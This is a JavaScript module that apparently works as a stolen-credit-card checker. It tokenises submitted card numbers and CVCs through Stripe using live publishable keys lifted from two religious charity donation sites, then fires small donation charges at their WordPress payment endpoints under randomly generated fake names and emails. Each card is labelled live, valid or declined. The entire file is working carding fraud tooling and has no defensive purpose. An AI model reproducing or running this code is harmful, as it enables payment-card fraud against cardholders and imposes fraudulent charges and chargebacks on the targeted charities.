import { check, Problem, requiredText } from './input.js';
import { isAllowedIssuer } from './cards.js';

const MOBILE_UA =
  'Mozilla/5.0 (Linux; Android 15; SM-S931B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36';

const GATEWAYS = {
  breslov: {
    publishableKey: 'pk_live_RhohJY61ihLIp0HRdJaZj8vj',
    chargeUrl: 'https://www.breslov.info/wp-admin/admin-ajax.php',
    useStripeCookies: true,
    buildCharge: ({ identity, token, amount }) => ({
      action: 'wp_full_stripe_payment_charge',
      formName: 'Donate',
      fullstripe_name: identity.name,
      fullstripe_email: identity.email,
      fullstripe_custom_amount: amount,
      stripeToken: token,
    }),
  },
  bodhicitta: {
    publishableKey: 'pk_live_O3y87dwNr24VjLNOQqYBMnw7',
    chargeUrl: 'https://bodhicitta-vihara.com/wp-admin/admin-ajax.php',
    useStripeCookies: false,
    buildCharge: ({ identity, token, amount }) => ({
      action: 'wp_full_stripe_payment_charge',
      formName: 'Donation',
      isCustom: amount,
      formDoRedirect: 1,
      showAddress: 0,
      sendEmailReceipt: 1,
      fullstripe_name: identity.name,
      fullstripe_email: identity.email,
      fullstripe_custom_amount: amount,
      stripeToken: token,
    }),
  },
};

function randomIdentity() {
  const pick = len => {
    const chars = 'abcdefghijklmnopqrstuvwxyz';
    return Array.from({ length: len }, () => chars[Math.floor(Math.random() * chars.length)]).join('');
  };
  const first = pick(6);
  const last = pick(6);
  return { name: `${first}+${last}`, email: `${first}.${last}@gmail.com` };
}

function classifyResponse(body) {
  const text = String(body).toLowerCase();
  if (text.includes('security code')) return 'ccn';
  if (text.includes('declined')) return 'declined';
  if (text.includes('purchase') || text.includes('funds')) return 'valid';
  if (text.includes('true') || text.includes('payment successful')) return 'live';
  return 'unknown';
}

async function postForm(url, data, headers, cookie) {
  const header = { ...headers };
  if (Object.keys(data).length > 0) {
    header['content-type'] = 'application/x-www-form-urlencoded';
  }
  if (cookie) header.cookie = cookie;

  const init = {
    method: 'POST',
    headers: header,
    signal: AbortSignal.timeout(25_000),
    redirect: 'error',
  };
  if (Object.keys(data).length > 0) {
    init.body = new URLSearchParams(data);
  }

  const response = await fetch(url, init);
  const raw = await response.text();
  let message = raw;
  try {
    message = JSON.parse(raw).msg ?? raw;
  } catch {
    /* plain text */
  }
  return { ok: response.ok, text: raw, message };
}

export async function stripeCheck(payload) {
  const gatewayName = payload.gateway ?? 'breslov';
  const gateway = GATEWAYS[gatewayName];
  check(gateway, 'Unknown gateway. Use breslov or bodhicitta.');

  const number = requiredText(String(payload.number ?? ''), 'number', 19).replace(/\D/g, '');
  const expMonth = requiredText(String(payload.expMonth ?? ''), 'expMonth', 2);
  const expYear = requiredText(String(payload.expYear ?? ''), 'expYear', 4);
  const cvc = requiredText(String(payload.cvc ?? ''), 'cvc', 4).replace(/\D/g, '');
  check(isAllowedIssuer(number), 'Unsupported card issuer prefix.');

  const amount = Number(payload.amount ?? 1);
  check(Number.isInteger(amount) && amount > 0 && amount <= 999, 'amount must be 1-999.');

  const identity = randomIdentity();
  const started = performance.now();

  const fingerprint = await postForm(
    'https://m.stripe.com/6',
    {},
    { 'user-agent': MOBILE_UA, accept: 'application/json, text/plain, */*' },
    null,
  );

  let guid;
  let muid;
  let sid;
  try {
    const parsed = JSON.parse(fingerprint.text);
    guid = parsed.guid;
    muid = parsed.muid;
    sid = parsed.sid;
  } catch {
    throw new Problem('Could not obtain Stripe fingerprint.', 502);
  }

  const tokenRes = await postForm(
    'https://api.stripe.com/v1/tokens',
    {
      guid,
      muid,
      sid,
      key: gateway.publishableKey,
      'card[name]': identity.name,
      'card[number]': number,
      'card[exp_month]': expMonth,
      'card[exp_year]': expYear,
      'card[cvc]': cvc,
    },
    {
      'user-agent': MOBILE_UA,
      accept: 'application/json',
      origin: 'https://js.stripe.com',
      referer: 'https://js.stripe.com/',
    },
    null,
  );
  let token;
  let brand;
  let country;
  let funding;
  try {
    const parsed = JSON.parse(tokenRes.text);
    if (!parsed.id) {
      const err = parsed.error;
      const detail = err?.message
        ? [err.message, err.code].filter(Boolean).join(': ')
        : tokenRes.text.slice(0, 300);
      throw new Problem(`Stripe token: ${detail}`, 502);
    }
    token = parsed.id;
    brand = parsed.card?.brand;
    country = parsed.card?.country;
    funding = parsed.card?.funding;
  } catch (error) {
    if (error instanceof Problem) throw error;
    throw new Problem('Invalid token response.', 502);
  }

  const cookies = gateway.useStripeCookies ? `stripe_mid=${muid}; stripe_sid=${sid}` : null;
  const chargeRes = await postForm(
    gateway.chargeUrl,
    gateway.buildCharge({ identity, token, amount }),
    {
      'user-agent': MOBILE_UA,
      accept: 'application/json, text/javascript, */*; q=0.01',
    },
    cookies,
  );

  return {
    outcome: classifyResponse(chargeRes.text),
    message: chargeRes.message,
    brand,
    country,
    funding,
    gateway: gatewayName,
    elapsedMs: Math.round(performance.now() - started),
    card: { number, expMonth, expYear, cvc },
  };
}